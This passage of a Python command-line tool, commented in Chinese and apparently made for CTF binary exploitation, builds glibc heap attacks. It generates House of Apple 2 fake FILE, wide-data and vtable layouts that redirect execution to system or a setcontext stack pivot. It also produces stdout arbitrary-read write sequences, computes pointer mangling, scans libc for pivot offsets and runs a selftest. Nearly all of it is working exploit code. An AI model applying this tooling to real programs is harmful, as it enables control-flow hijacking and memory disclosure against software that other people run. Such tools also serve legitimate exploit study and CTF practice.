            collisions.append({"uc_reg": name, "offset": hx(off), "file_field": hit_field[0],
                               "note": UC_NOTE.get(name, "同一格双语义")})

    # 同一地址被两个语义抢：不给解法的表等于坑人，这里逐条标出来。
    # 按真实地址聚合（不是按偏移），否则 file@0x20 与 wide@0x20 会被错判成争用。
    buckets = {}
    for item in writes:
        key = item["addr"] if item["addr"] else "%s|%s" % (item["group"], item["offset"])
        buckets.setdefault(key, []).append(item)
    conflicts = []
    for key, items in buckets.items():
        vals = set(i["value"] for i in items)
        if len(vals) > 1:
            off = items[0]["offset"]
            entry = {"addr": key, "offset": off,
                     "fields": ["%s=%s" % (i["field"], i["value"]) for i in items],
                     "resolution": "只能取一个值：改布局让两者一致，或换一条链"}
            if int(off, 16) == 0xA0 and uc_used:
                entry["resolution"] = ("0xa0 同时是 _wide_data 与 uc.rsp：setcontext 的 rsp 必须等于 _wide_data，"
                                       "所以伪造 wide 结构就摆在你想要的栈位置；"
                                       "wide 前 0x18 字节不是 ROP 槽，用 `add rsp,0x18; ret` 之类跳过")
            elif int(off, 16) == 0xE0 and uc_used:
                entry["resolution"] = ("0xe0 是 fnstcw 的写入目标（存的是指针不是值）：给个堆内可写地址即可，"
                                       "被写坏的只是那两字节内容")
            conflicts.append(entry)

    pre = list(APPLE_PRE)
    if uc_used:
        pre.append("用 setcontext 当 __doallocate 时，[fake_file+0xe0] 必须是可写指针（fnstcw 会写 2 字节），"
                   "[fake_file+0x1c0] 必须可读（ldmxcsr），所以伪造块至少 0x1c8 字节（chunk 申请 >= 0x1c0）")
        if regs and regs.get("rsp") is not None and parse_int(regs["rsp"], "--rsp") != fw:
            pre.append("注意：--rsp(%s) != --fake-wide(%s)，但两者都写 0xa0 —— setcontext 会把 rsp 设成 "
                       "_wide_data 的值，所以实际生效的是 _wide_data；要让 ROP 链落在你给的位置，"
                       "把 --rsp 设成 fake_wide" % (regs["rsp"], hx(fw)))
    if shift == 0:
        pre.append("本次 shift=0：vtable 直接取 _IO_wfile_jumps，靠的是 0x18 槽（__overflow）；"
                   "若你的 libc 走 0x38 槽（__xsputn），改用 --vtable-slot 0x38 得 -0x20")
    else:
        pre.append("本次 shift=%d：+%s 槽（0x%x）落到 _IO_wfile_jumps+0x18 == _IO_wfile_overflow"
                   % (shift, hx(slot), slot))
    return {"fake_file": hx(ff), "fake_wide": hx(fw), "fake_vtable": hx(fv),
            "target": hx(hit), "setcontext": hx(sc) if sc is not None else None,
            "wfile_jumps": hx(wj) if wj is not None else None,
            "vtable_slot": hx(slot), "vtable_shift": shift, "vtable_value": hx(vtable_val),
            "flags": flags_repr, "wide_mode": wide_mode,
            "writes": writes, "collisions": collisions, "conflicts": conflicts,
            "preconditions": pre,
            "chain": ["exit()/main 返回 → __run_exit_handlers → _IO_cleanup → _IO_flush_all_lockp",
                      "_IO_flush_all_lockp 读到 fake_file（_IO_list_all 或 _chain 链）",
                      "判据：_mode<=0 时 _IO_write_ptr(1) > _IO_write_base(0)；_mode>0 时看 wide 侧",
                      "_IO_OVERFLOW(fake_file) → vtable[0x18] == _IO_wfile_overflow",
                      "_IO_wfile_overflow: flags&0x8==0 → wide=_IO_wide_data → wide[0x18]==0 → _IO_wdoallocbuf",
                      "_IO_wdoallocbuf → call [wide[0xe0] + 0x68] == target，rdi = fake_file"],
            "rc": 0}


# ------------------------------------------------------------------ stdout 任意读

STDOUT_RESTORE = [
    (0x00, "_flags", 0xFBAD2887, "还原成正常 stdout 的 flags，否则后续 printf 全部静默或段错误"),
    (0x20, "_IO_write_base", 0x0, "还原时按你程序里真实缓冲地址填；这里只是占位 0"),
    (0x28, "_IO_write_ptr", 0x0, "同上"),
]


def stdout_leak(target, length, stdout_addr=None, flags=None, restore=False) -> dict:
    tgt = parse_int(target, "--target")
    ln = parse_int(length, "--len")
    if ln <= 0:
        raise HelperError("--len 必须是正数")
    sa = parse_int(stdout_addr, "--stdout") if stdout_addr is not None else None
    fl = parse_int(flags, "--flags") if flags is not None else 0xFBAD1800
    writes = [
        {"offset": "0x0", "field": "_flags", "value": hx(fl),
         "note": "0xfbad1800 = MAGIC|IS_APPENDING(0x1000)|CURRENTLY_PUTTING(0x800)；不要带 0x8(_IO_NO_WRITES)"},
        {"offset": "0x8", "field": "_IO_read_ptr", "value": "0x0", "note": "清 0：读侧指针全空，写侧才会 flush"},
        {"offset": "0x10", "field": "_IO_read_end", "value": "0x0", "note": "清 0 才能骗过 _IO_file_xsputn 的现场校验"},
        {"offset": "0x18", "field": "_IO_read_base", "value": "0x0", "note": "同上"},
        {"offset": "0x20", "field": "_IO_write_base", "value": hx(tgt), "note": "泄露起点（任意地址）"},
        {"offset": "0x28", "field": "_IO_write_ptr", "value": hx(tgt + ln), "note": "泄露终点 = 起点 + len"},
        {"offset": "0x30", "field": "_IO_write_end", "value": hx(tgt + ln), "note": ">= write_ptr，否则 _IO_do_write 的区间检查会 abort"},
        {"offset": "0x38", "field": "_IO_buf_base", "value": "0x0", "note": "清 0；留着旧堆地址会影响 buf 判定"},
        {"offset": "0x40", "field": "_IO_buf_end", "value": "0x0", "note": "可与 buf_base 一起清 0"},
    ]
    for w in writes:
        if sa is not None:
            w["addr"] = hx(sa + int(w["offset"], 16))
        else:
            w["addr"] = None
            w["note"] += "（未给 --stdout：地址 unknown）"
    notes = [
        "改完必须触发一次 flush（printf/puts/fflush(stdout)/exit），否则缓冲区里什么都没写出去",
        "泄露完立刻把 _flags 改回 0xfbad2887，并把 write_base/write_ptr 写回原值，否则后续输出全乱",
        "若目标地址不可读，read 侧不会报错：表现是输出截断 —— 先用可读地址验证一次",
        "2.34+ 没有 hook，任意读通常就是配合 FSOP 把栈/堆地址一次问清",
    ]
    res = {"stdout": hx(sa) if sa is not None else None, "target": hx(tgt), "len": hx(ln),
           "flags": hx(fl), "writes": writes, "notes": notes,
           "restore": ([{"addr": hx(sa + off) if sa is not None else None,
                         "offset": hx(off), "field": f, "value": hx(v), "note": n}
                        for (off, f, v, n) in STDOUT_RESTORE] if restore else []),
           "rc": 0}
    return res


# ------------------------------------------------------------------ PTR_MANGLE

def _rol(x, n, bits):
    mask = (1 << bits) - 1
    x &= mask
    n %= bits
    return ((x << n) | (x >> (bits - n))) & mask


def _ror(x, n, bits):
    mask = (1 << bits) - 1
    x &= mask
    n %= bits
    return ((x >> n) | (x << (bits - n))) & mask


def ptr_mangle(value, guard=0, bits=64, mode="mangle") -> dict:
    v = parse_int(value, "--value")
    g = parse_int(guard, "--guard") if guard is not None else 0
    bits = int(bits)
    if bits not in (32, 64):
        raise HelperError("--bits 只支持 32/64")
    mask = (1 << bits) - 1
    v &= mask
    g &= mask
    shift = 17 if bits == 64 else 9
    if mode == "mangle":
        out = _rol(v ^ g, shift, bits)
        expr = "rol(0x%x ^ 0x%x, %d)" % (v, g, shift)
    elif mode == "demangle":
        out = _ror(v, shift, bits) ^ g
        expr = "ror(0x%x, %d) ^ 0x%x" % (v, shift, g)
    else:
        raise HelperError("--mode 只支持 mangle/demangle")
    return {"bits": bits, "mode": mode, "value": hx(v), "guard": hx(g), "shift": shift,
            "result": hx(out & mask), "expr": expr,
            "apply_to": ["_exit_funcs->fns[i].flavor（2.34+ 存了 mangled 函数指针）",
                         "exit_function 的 func 字段（老版本 _exit_funcs 直接 mangled）",
                         "_IO_strfile 里做函数指针伪造时同理"],
            "guard_hint": "guard 在 TLS：gdb `p/x *(unsigned long*)($fs_base+0x30)`；"
                          "libc 里通常没有 __pointer_chk_guard 导出符号",
            "rc": 0}


# ------------------------------------------------------------------ 渲染

def emit_json(obj):
    print(json.dumps(obj, ensure_ascii=False, indent=2))


def render_offsets(r):
    print("glibc   : %s%s" % (r["glibc"],
                              "（libc 实测 %s）" % r["libc_version_detected"]
                              if r["libc_version_detected"] else ""))
    print("_IO_FILE 关键字段：")
    for f in r["file_fields"]:
        if f["offset"] in ("0x0", "0x20", "0x28", "0x38", "0x68", "0x70", "0x88", "0xc0", "0xa0", "0xd8"):
            print("  %-16s %-6s %-10s %s" % (f["name"], f["offset"], f["type"], f["source"]))
    print("_IO_wide_data：")
    for f in r["wide_fields"]:
        print("  %-16s %-6s %-10s %s" % (f["name"], f["offset"], f["type"], f["source"]))
    print("_IO_jump_t（攻击相关槽位）：")
    for j in r["jump_fields"]:
        if j["name"] in ("__finish", "__overflow", "__uflow", "__xsputn", "__sync", "__doallocate"):
            print("  %-14s %-6s %s" % (j["name"], j["offset"], j["source"]))
    print("尺寸：")
    for s in r["sizes"]:
        print("  %-16s %-6s %s" % (s["name"], s["size"], s["note"]))
    print("符号：")
    for s in r["symbols"]:
        print("  %-22s %-12s %s" % (s["name"], s["offset"] or "unknown", s["source"]))
    if r["symbols_unknown"]:
        print("未解析：")
        for u in r["symbols_unknown"]:
            print("  %-22s %s｜%s" % (u["name"], u["why"], u["how"]))
    print("版本要点：")
    for n in r["version_notes"]:
        print("  - %s" % n)
    print("复核：")
    for v in r["verify"]:
        print("  $ %s" % v)


def render_setcontext(r):
    if not r.get("pivot"):
        print("setcontext : %s" % r["setcontext"])
        print("verdict    : %s" % r["verdict"])
        print("next       : %s" % r["next"])
        return
    p = r["pivot"]
    print("setcontext : %s   (libc %s)" % (r["setcontext"], r["libc_version"] or "?"))
    print("pivot      : +%s  @ %s   %s   基址寄存器=%s"
          % (p["offset"], p["vaddr"], p["insn"], p["base_reg"]))
    print("uc slots   :")
    for name in ("rdi", "rsi", "rbp", "rbx", "rdx", "rax", "rcx", "rsp", "rip",
                 "r8", "r9", "r12", "r13", "r14", "r15"):
        if name in r["uc_slots_hit"]:
            print("  %-4s disp=%s  命中于 +%s" % (name, hx(UC_SLOTS[name]),
                                                 r["uc_slots_hit"][name]["insn_off"]))
    print("rax 被清   : %s" % r["rax_clobbered"])
    for n in r["notes"]:
        print("  note : %s" % n)
    print("verify     : %s" % r["verify"])


def render_apple2(r):
    print("fake_file=%s  fake_wide=%s  fake_vtable=%s"
          % (r["fake_file"], r["fake_wide"], r["fake_vtable"]))
    print("vtable     : %s   (slot=%s, shift=%+d, _IO_wfile_jumps=%s)"
          % (r["vtable_value"], r["vtable_slot"], r["vtable_shift"],
             r["wfile_jumps"] or "unknown"))
    print("flags      : %s" % r["flags"])
    print("布局表（offset → value → 含义）：")
    for w in r["writes"]:
        print("  [%-8s] %-6s %-18s %-14s %s"
              % (w["group"], w["offset"], w["field"], w["value"],
                 (w["addr"] or "unknown") + "  " + w["note"]))
    print("调用链：")
    for i, step in enumerate(r["chain"], 1):
        print("  %d. %s" % (i, step))
    print("前置条件：")
    for p in r["preconditions"]:
        print("  - %s" % p)
    if r["collisions"]:
        print("同格双语义（FILE 字段与 ucontext 槽重叠）：")
        for c in r["collisions"]:
            print("  %-4s @%s == %s  %s" % (c["uc_reg"], c["offset"], c["file_field"], c["note"]))
    if r["conflicts"]:
        print("同偏移争用（必须只留一个值）：")
        for c in r["conflicts"]:
            print("  @%s  %s" % (c["offset"], " | ".join(c["fields"])))
            print("        解法: %s" % c["resolution"])


def render_stdout(r):
    print("stdout=%s  target=%s  len=%s  flags=%s"
          % (r["stdout"] or "unknown", r["target"], r["len"], r["flags"]))
    print("写序列：")
    for w in r["writes"]:
        print("  %-6s %-14s %-12s %s" % (w["offset"], w["field"], w["value"],
                                         (w["addr"] or "") + " " + w["note"]))
    if r["restore"]:
        print("还原：")
        for w in r["restore"]:
            print("  %-6s %-14s %-12s %s" % (w["offset"], w["field"], w["value"], w["note"]))
    for n in r["notes"]:
        print("  note : %s" % n)


def render_mangle(r):
    print("%s: %s  guard=%s  bits=%d(rol %d)"
          % (r["mode"], r["value"], r["guard"], r["bits"], r["shift"]))
    print("result : %s" % r["result"])
    print("expr   : %s" % r["expr"])
    print("guard  : %s" % r["guard_hint"])


# ------------------------------------------------------------------ selftest

def selftest() -> dict:
    checks = []

    def eq(name, got, want):
        checks.append({"check": name, "got": got, "want": want, "ok": got == want})

    # 1) 字段偏移表自洽：_IO_FILE_plus = vtable(0xd8)+8，_wide_data 在 0xa0
    fmap = {n: o for (n, o, _t, _s) in FILE_FIELDS}
    eq("file.vtable", fmap["vtable"], 0xD8)
    eq("file.plus_size", fmap["vtable"] + 8, 0xE0)
    eq("file.wide_data", fmap["_wide_data"], 0xA0)
    eq("file.chain", fmap["_chain"], 0x68)
    eq("file.mode", fmap["_mode"], 0xC0)
    wmap = {n: o for (n, o, _t, _s) in WIDE_FIELDS}
    eq("wide.write_base", wmap["_IO_write_base"], 0x18)
    eq("wide.buf_base", wmap["_IO_buf_base"], 0x30)
    eq("wide.vtable", wmap["_wide_vtable"], 0xE0)
    jmap = {n: o for (n, o, _s) in JUMP_FIELDS}
    eq("jump.overflow", jmap["__overflow"], 0x18)
    eq("jump.doallocate", jmap["__doallocate"], 0x68)
    eq("jump.xsputn", jmap["__xsputn"], 0x38)

    # 2) PTR_MANGLE 往返 + 已知向量
    eq("mangle(1,0)", ptr_mangle("0x1", "0x0", 64, "mangle")["result"], "0x20000")
    eq("demangle(0x20000,0)", ptr_mangle("0x20000", "0x0", 64, "demangle")["result"], "0x1")
    m = ptr_mangle("0x7ffff7fc4be0", "0x1234567890", 64, "mangle")["result"]
    d = ptr_mangle(m, "0x1234567890", 64, "demangle")["result"]
    eq("mangle_roundtrip64", d, "0x7ffff7fc4be0")
    m32 = ptr_mangle("0x56555000", "0x1234", 32, "mangle")["result"]
    d32 = ptr_mangle(m32, "0x1234", 32, "demangle")["result"]
    eq("mangle_roundtrip32", d32, "0x56555000")
    eq("mangle32_shift", ptr_mangle("0x1", "0x0", 32, "mangle")["shift"], 9)
    eq("rol_wrap", ptr_mangle("0x8000000000000000", "0x0", 64, "mangle")["result"], "0x10000")

    # 3) House of Apple 2 布局算术
    a = apple2("0x5555555592a0", "0x5555555593a0", "0x5555555594a0",
               target="0x7ffff7d54790", wfile_jumps="0x7ffff7de6228",
               vtable_slot="0x18")
    eq("apple.shift_18", a["vtable_shift"], 0)
    eq("apple.vtable_18", a["vtable_value"], "0x7ffff7de6228")
    eq("apple.doalloc_slot", [w for w in a["writes"] if w["field"] == "__doallocate"][0]["offset"], "0x68")
    eq("apple.doalloc_addr", [w for w in a["writes"] if w["field"] == "__doallocate"][0]["addr"],
       "0x555555559508")
    eq("apple.flags_low_clear", (int(a["flags"].split("→ ")[-1], 16) & 0x8), 0)
    eq("apple.write_ptr", [w for w in a["writes"] if w["field"] == "_IO_write_ptr"][0]["value"], "0x1")
    a2 = apple2("0x5555555592a0", "0x5555555593a0", "0x5555555594a0",
                target="0x7ffff7d54790", wfile_jumps="0x7ffff7de6228", vtable_slot="0x38")
    eq("apple.shift_38", a2["vtable_shift"], -0x20)
    eq("apple.vtable_38", a2["vtable_value"], "0x7ffff7de6208")
    a3 = apple2("0x5555555592a0", "0x5555555593a0", "0x5555555594a0",
                target="0x7ffff7d462fd", setcontext="0x7ffff7d462c0",
                wfile_jumps="0x7ffff7de6228",
                regs={"rip": "0x7ffff7d9d000", "rsp": "0x555555559800", "rdi": "0x7ffff7e12345"})
    eq("apple.uc_rip_addr", [w for w in a3["writes"] if w["field"] == "uc.rip"][0]["addr"],
       "0x555555559348")
    eq("apple.uc_rsp_off", [w for w in a3["writes"] if w["field"] == "uc.rsp"][0]["offset"], "0xa0")
    eq("apple.uc_rdi_collision",
       any(c["uc_reg"] == "rdi" and c["file_field"] == "_chain" for c in a3["collisions"]), True)

    # 4) stdout leak 序列
    s = stdout_leak("0x7ffff7e00000", "0x40", stdout_addr="0x7ffff7f085c0", restore=True)
    eq("stdout.flags", s["writes"][0]["value"], "0xfbad1800")
    eq("stdout.write_base", s["writes"][4]["value"], "0x7ffff7e00000")
    eq("stdout.write_ptr", s["writes"][5]["value"], "0x7ffff7e00040")
    eq("stdout.addr", s["writes"][5]["addr"], "0x7ffff7f085e8")
    eq("stdout.restore_flags", s["restore"][0]["value"], "0xfbad2887")
    eq("stdout.buf_base_clear", s["writes"][7]["value"], "0x0")

    # 5) offsets：无 libc 时符号一律 unknown（不许编数）
    o = offsets("2.35")
    eq("offsets.no_libc_symbol_unknown", o["symbols"][0]["offset"], None)
    eq("offsets.ver", o["glibc"], "2.35")
    eq("offsets.notes_2.35", ("hooks 只剩符号，语义已移除：readelf 能看到 __free_hook，写它没有任何效果"
                             in o["version_notes"]), True)
    eq("offsets.jump_doalloc", [j for j in o["jump_fields"] if j["name"] == "__doallocate"][0]["offset"], "0x68")

    # 6) 错误路径不打 traceback
    for fn, tag in ((lambda: parse_int(None, "--x"), "None"),
                    (lambda: ptr_mangle("0x1", "0x0", 64, "bad"), "mode"),
                    (lambda: stdout_leak("0x1000", "0x0"), "len"),
                    (lambda: setcontext_scan(None), "no-libc")):
        try:
            fn()
            checks.append({"check": "raise_%s" % tag, "got": "no-raise", "want": "HelperError",
                           "ok": False})
        except HelperError:
            checks.append({"check": "raise_%s" % tag, "got": "HelperError",
                           "want": "HelperError", "ok": True})

    failed = [c for c in checks if not c["ok"]]
    return {"checks": checks, "total": len(checks), "failed": len(failed), "ok": not failed,
            "failed_list": [c["check"] for c in failed]}


# ------------------------------------------------------------------ CLI

def cmd_offsets(ns):
    r = offsets(ns.glibc, ns.libc, ns.bits)
    if ns.json:
        emit_json(r)
    else:
        render_offsets(r)
    return 0


def cmd_scan(ns):
    r = setcontext_scan(ns.libc, ns.glibc, ns.limit)
    if ns.json:
        emit_json(r)
    else:
        render_setcontext(r)
    return r["rc"]


def cmd_apple(ns):
    regs = {"rip": ns.rip, "rsp": ns.rsp, "rdi": ns.rdi, "rsi": ns.rsi, "rdx": ns.rdx,
            "rbx": ns.rbx, "rbp": ns.rbp, "rax": ns.rax, "rcx": ns.rcx,
            "r8": ns.r8, "r9": ns.r9, "r12": ns.r12, "r13": ns.r13,
            "r14": ns.r14, "r15": ns.r15}
    r = apple2(ns.fake_file, ns.fake_wide, ns.fake_vtable, ns.target, ns.setcontext,
               ns.wfile_jumps, ns.vtable_slot, ns.flags, ns.flags_str, ns.wide_mode,
               regs, ns.libc)
    if ns.json:
        emit_json(r)
    else:
        render_apple2(r)
    if ns.out:
        lines = ["# House of Apple 2 布局清单（addr value 顺序，仅供 pwntools 抄写）"]
        for w in r["writes"]:
            lines.append("%-10s %-18s %s" % (w["addr"] or "unknown", w["value"], w["field"]))
        parent = os.path.dirname(os.path.abspath(ns.out))
        if parent and not os.path.isdir(parent):
            os.makedirs(parent, exist_ok=True)
        with open(ns.out, "w", encoding="utf-8", newline="\n") as fh:
            fh.write("\n".join(lines) + "\n")
        if not ns.json:
            print("[ok] 布局清单 → %s" % ns.out)
    return 0


def cmd_stdout(ns):
    r = stdout_leak(ns.target, ns.len, ns.stdout, ns.flags, ns.restore)
    if ns.json:
        emit_json(r)
    else:
        render_stdout(r)
    return 0


def cmd_mangle(ns):
    r = ptr_mangle(ns.value, ns.guard, ns.bits, ns.mode)
    if ns.json:
        emit_json(r)
    else:
        render_mangle(r)
    return 0


def cmd_selftest(ns):
    r = selftest()
    if ns.json:
        emit_json(r)
    else:
        for c in r["checks"]:
            print("  [%s] %-30s got=%r want=%r"
                  % ("PASS" if c["ok"] else "FAIL", c["check"], c["got"], c["want"]))
        print("total=%d failed=%d" % (r["total"], r["failed"]))
    return 0 if r["ok"] else 1


def main(argv=None):
    for stream in (sys.stdout, sys.stderr):
        try:
            stream.reconfigure(errors="replace")
        except (AttributeError, ValueError):
            pass
    ap = argparse.ArgumentParser(
        prog="helper.py",
        description="pwn-heap-fsop-iofile：IO 字段偏移 / apple2 伪造结构 / stdout 任意读 / PTR_MANGLE / setcontext 落点",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="示例:\n"
               "  helper.py offsets --glibc 2.42 --libc ./libc.so.6 --json\n"
               "  helper.py setcontext-scan --libc ./libc.so.6\n"
               "  helper.py apple2 --fake-file 0x5555555592a0 --fake-wide 0x5555555593a0 "
               "--fake-vtable 0x5555555594a0 --target 0x7ffff7d54790 --libc ./libc.so.6\n"
               "  helper.py stdout-leak --target 0x7ffff7e00000 --len 0x40 --stdout 0x7ffff7f085c0\n"
               "  helper.py ptr-mangle --value 0x7ffff7fc4be0 --guard 0x1234567890 --mode mangle")
    sub = ap.add_subparsers(dest="cmd", required=True)

    p = sub.add_parser("offsets", help="按 glibc 版本出字段偏移表；给 --libc 则解析真实符号")
    p.add_argument("--glibc", default=None, help="2.31/2.35/2.39/2.42；给了 --libc 会自动以 libc 版本串为准")
    p.add_argument("--libc", default=None)
    p.add_argument("--bits", type=int, default=64, choices=[32, 64])
    p.add_argument("--json", action="store_true")
    p.set_defaults(func=cmd_offsets)

    p = sub.add_parser("setcontext-scan", help="在目标 libc 上量 pivot 偏移与 rdi/rdx 基址")
    p.add_argument("--libc", required=True)
    p.add_argument("--glibc", default=None)
    p.add_argument("--limit", type=lambda s: int(s, 0), default=0x200)
    p.add_argument("--json", action="store_true")
    p.set_defaults(func=cmd_scan)

    p = sub.add_parser("apple2", help="House of Apple 2 伪造结构（三层）布局生成")
    p.add_argument("--fake-file", required=True)
    p.add_argument("--fake-wide", required=True)
    p.add_argument("--fake-vtable", required=True)
    p.add_argument("--target", default=None, help="__doallocate 落点（system / setcontext+pivot）")
    p.add_argument("--setcontext", default=None, help="setcontext 基址：给出即把 fake FILE 当 ucontext")
    p.add_argument("--wfile-jumps", default=None, help="_IO_wfile_jumps 基址；省略则用 --libc 解析")
    p.add_argument("--vtable-slot", default="0x18",
                   help="触发路径读的槽位：0x18 → shift 0；0x38 → shift -0x20")
    p.add_argument("--flags", default=None)
    p.add_argument("--flags-str", default=None, help="把字符串塞进 _flags（如 '  sh;'）")
    p.add_argument("--wide-mode", action="store_true", help="_mode=1，走 wide 判据")
    for reg in ("rip", "rsp", "rdi", "rsi", "rdx", "rbx", "rbp", "rax", "rcx",
                "r8", "r9", "r12", "r13", "r14", "r15"):
        p.add_argument("--%s" % reg, default=None)
    p.add_argument("--libc", default=None)
    p.add_argument("--out", default=None)
    p.add_argument("--json", action="store_true")
    p.set_defaults(func=cmd_apple)

    p = sub.add_parser("stdout-leak", help="_IO_2_1_stdout_ 任意读的 qword 序列")
    p.add_argument("--target", required=True)
    p.add_argument("--len", required=True)
    p.add_argument("--stdout", default=None)
    p.add_argument("--flags", default=None)
    p.add_argument("--restore", action="store_true", help="同时给还原序列")
    p.add_argument("--json", action="store_true")
    p.set_defaults(func=cmd_stdout)

    p = sub.add_parser("ptr-mangle", help="PTR_MANGLE / PTR_DEMANGLE")
    p.add_argument("--value", required=True)
    p.add_argument("--guard", default=None)
    p.add_argument("--bits", type=int, default=64, choices=[32, 64])
    p.add_argument("--mode", default="mangle", choices=["mangle", "demangle"])
    p.add_argument("--json", action="store_true")
    p.set_defaults(func=cmd_mangle)

    p = sub.add_parser("selftest", help="内置断言（不读外部文件）")
    p.add_argument("--json", action="store_true")
    p.set_defaults(func=cmd_selftest)

    ns = ap.parse_args(argv)
    try:
        return ns.func(ns)
    except HelperError as exc:
        print("[错误] %s" % exc, file=sys.stderr)
        return 2


if __name__ == "__main__":
    sys.exit(main())
